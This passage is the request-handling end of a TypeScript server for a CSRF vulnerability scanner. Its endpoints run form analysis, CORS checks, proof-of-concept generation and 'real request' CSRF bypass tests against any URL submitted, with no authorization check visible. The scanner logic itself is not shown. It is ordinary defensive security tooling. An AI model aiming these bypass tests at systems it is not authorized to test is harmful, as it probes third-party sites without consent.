  // CORS headers
  const corsHeaders = {
    "Access-Control-Allow-Origin": "*",
    "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type, Authorization",
    "Content-Type": "application/json",
  };

  // Handle preflight
  if (request.method === "OPTIONS") {
    return new Response(null, { status: 204, headers: corsHeaders });
  }

  try {
    // Health check endpoint
    if (path === "/health" || path === "/") {
      return Response.json({
        success: true,
        data: {
          service: "CSRF Scanner (Production-Ready v2.0)",
          version: "2.0.0",
          status: "healthy",
          timestamp: getTimestamp(),
          port: PORT,
          capabilities: {
            realHtmlParsing: true,
            realHttpAnalysis: true,
            cookieAnalysis: true,
            tokenValidation: true,
            bypassTesting: true,
            corsDetection: true,
            pocGeneration: true,
            scoringSystem: true,
          },
          endpoints: [
            "GET /health - Health check",
            "GET /api/info - Service information",
            "POST /api/scan - Full CSRF scan (REAL analysis)",
            "POST /api/quick-scan - Quick scan (forms only)",
            "POST /api/bypass-test - Bypass tests only",
            "POST /api/cors-check - CORS misconfiguration check",
            "GET /api/token-patterns - Known CSRF token patterns",
          ],
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // Service info endpoint
    if (path === "/api/info") {
      return Response.json({
        success: true,
        data: {
          service: "CSRF Token Vulnerability Scanner",
          version: "2.0.0",
          description: "PRODUCTION-READY CSRF vulnerability detection tool with real HTTP analysis",
          capabilities: {
            formAnalysis: true,
            tokenValidation: true,
            bypassTesting: true,
            corsDetection: true,
            cookieAnalysis: true,
            pocGeneration: true,
            riskAssessment: true,
            scoringSystem: true,
          },
          supportedTokenPatterns: CSRF_TOKEN_PATTERNS.length,
          bypassTechniques: 7,
          corsChecks: 6,
          features: [
            "Real HTML form parsing",
            "Real HTTP request/response analysis",
            "Cookie SameSite attribute verification",
            "Token entropy calculation",
            "Proof of Concept generation",
            "Security scoring (0-100)",
          ],
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // Token patterns endpoint
    if (path === "/api/token-patterns") {
      return Response.json({
        success: true,
        data: {
          patterns: CSRF_TOKEN_PATTERNS.map(p => ({
            name: p.name,
            pattern: p.pattern.source,
            description: p.description,
          })),
          count: CSRF_TOKEN_PATTERNS.length,
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // Full CSRF scan endpoint - MAIN ENDPOINT
    if (path === "/api/scan" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      const targetUrl = body.url || body.target;

      if (!targetUrl) {
        return Response.json({
          success: false,
          error: "Missing required parameter: url",
          timestamp: getTimestamp(),
        }, { status: 400, headers: corsHeaders });
      }

      console.log(`[${getTimestamp()}] Starting FULL CSRF scan for: ${targetUrl}`);
      
      const results = await performCSRFScan(targetUrl, {
        runBypassTests: body.bypassTests !== false,
        runCORSTests: body.corsTests !== false,
        maxForms: body.maxForms || 10,
      });

      console.log(`[${getTimestamp()}] CSRF scan completed: Score=${results.securityScore}, Risk=${results.overallRiskLevel}`);

      return Response.json({
        success: true,
        data: results,
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // Quick scan endpoint (forms only, no bypass/CORS tests)
    if (path === "/api/quick-scan" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      const targetUrl = body.url || body.target;

      if (!targetUrl) {
        return Response.json({
          success: false,
          error: "Missing required parameter: url",
          timestamp: getTimestamp(),
        }, { status: 400, headers: corsHeaders });
      }

      const results = await performCSRFScan(targetUrl, {
        runBypassTests: false,
        runCORSTests: false,
        maxForms: body.maxForms || 20,
      });

      return Response.json({
        success: true,
        data: {
          ...results,
          note: "Quick scan - forms analysis only. Use /api/scan for full analysis.",
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // Bypass tests only endpoint
    if (path === "/api/bypass-test" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      const targetUrl = body.url || body.target;

      if (!targetUrl) {
        return Response.json({
          success: false,
          error: "Missing required parameter: url",
          timestamp: getTimestamp(),
        }, { status: 400, headers: corsHeaders });
      }

      const page = await fetchPage(targetUrl);
      const forms = parseForms(page.html, targetUrl);
      const targetForm = forms.find(f => STATE_CHANGING_METHODS.includes(f.method)) || forms[0];

      if (!targetForm) {
        return Response.json({
          success: true,
          data: {
            message: "No forms found on target page",
            bypassTests: [],
          },
          timestamp: getTimestamp(),
        }, { headers: corsHeaders });
      }

      const bypassTests = await runBypassTests(targetUrl, targetForm);

      return Response.json({
        success: true,
        data: {
          targetUrl,
          formAnalyzed: {
            action: targetForm.action,
            method: targetForm.method,
            hasCsrfToken: targetForm.hasCsrfToken,
            tokenName: targetForm.tokenName,
          },
          bypassTests,
          summary: {
            totalTests: bypassTests.length,
            successfulBypasses: bypassTests.filter(b => b.successful).length,
            highestRisk: bypassTests.reduce((highest, test) => {
              const order: Record<RiskLevel, number> = { CRITICAL: 4, HIGH: 3, MEDIUM: 2, LOW: 1, INFO: 0 };
              return order[test.riskLevel] > order[highest] ? test.riskLevel : highest;
            }, "INFO" as RiskLevel),
          },
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // CORS check only endpoint
    if (path === "/api/cors-check" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      const targetUrl = body.url || body.target;

      if (!targetUrl) {
        return Response.json({
          success: false,
          error: "Missing required parameter: url",
          timestamp: getTimestamp(),
        }, { status: 400, headers: corsHeaders });
      }

      const corsResults = await detectCORSMisconfigurations(targetUrl);

      return Response.json({
        success: true,
        data: {
          targetUrl,
          corsResults,
          summary: {
            totalChecks: corsResults.length,
            vulnerabilities: corsResults.filter(c => c.vulnerable).length,
            highestRisk: corsResults.reduce((highest, result) => {
              const order: Record<RiskLevel, number> = { CRITICAL: 4, HIGH: 3, MEDIUM: 2, LOW: 1, INFO: 0 };
              return result.vulnerable && order[result.riskLevel] > order[highest] ? result.riskLevel : highest;
            }, "INFO" as RiskLevel),
          },
        },
        timestamp: getTimestamp(),
      }, { headers: corsHeaders });
    }

    // 404 for unknown routes
    return Response.json({
      success: false,
      error: "Endpoint not found",
      availableEndpoints: [
        "GET /health",
        "GET /api/info",
        "POST /api/scan",
        "POST /api/quick-scan",
        "POST /api/bypass-test",
        "POST /api/cors-check",
        "GET /api/token-patterns",
      ],
      timestamp: getTimestamp(),
    }, { status: 404, headers: corsHeaders });

  } catch (error) {
    console.error(`[${getTimestamp()}] Error handling request:`, error);
    return Response.json({
      success: false,
      error: (error as Error).message || "Internal server error",
      timestamp: getTimestamp(),
    }, { status: 500, headers: corsHeaders });
  }
}

// ============================================================================
// Start Server
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════════╗
║     CSRF Token Vulnerability Scanner v2.0.0 (PRODUCTION)         ║
║     Enterprise Security Audit Platform                           ║
╠═══════════════════════════════════════════════════════════════════╣
║  PRODUCTION FEATURES:                                            ║
║  ✓ Real HTML form parsing                                        ║
║  ✓ Real HTTP request/response analysis                           ║
║  ✓ Cookie SameSite attribute verification                        ║
║  ✓ Token entropy & predictability analysis                       ║
║  ✓ 7 CSRF bypass technique tests (real requests)                 ║
║  ✓ 6 CORS misconfiguration detections                            ║
║  ✓ Proof of Concept (PoC) generation                             ║
║  ✓ Security Scoring System (0-100)                               ║
║  ✓ Actionable recommendations                                    ║
╠═══════════════════════════════════════════════════════════════════╣
║  Starting server on http://localhost:${PORT}                          ║
╚═══════════════════════════════════════════════════════════════════╝
`);

serve({
  port: PORT,
  fetch: handleRequest,
});

console.log(`[${getTimestamp()}] CSRF Scanner (Production-Ready v2.0) started successfully on port ${PORT}`);
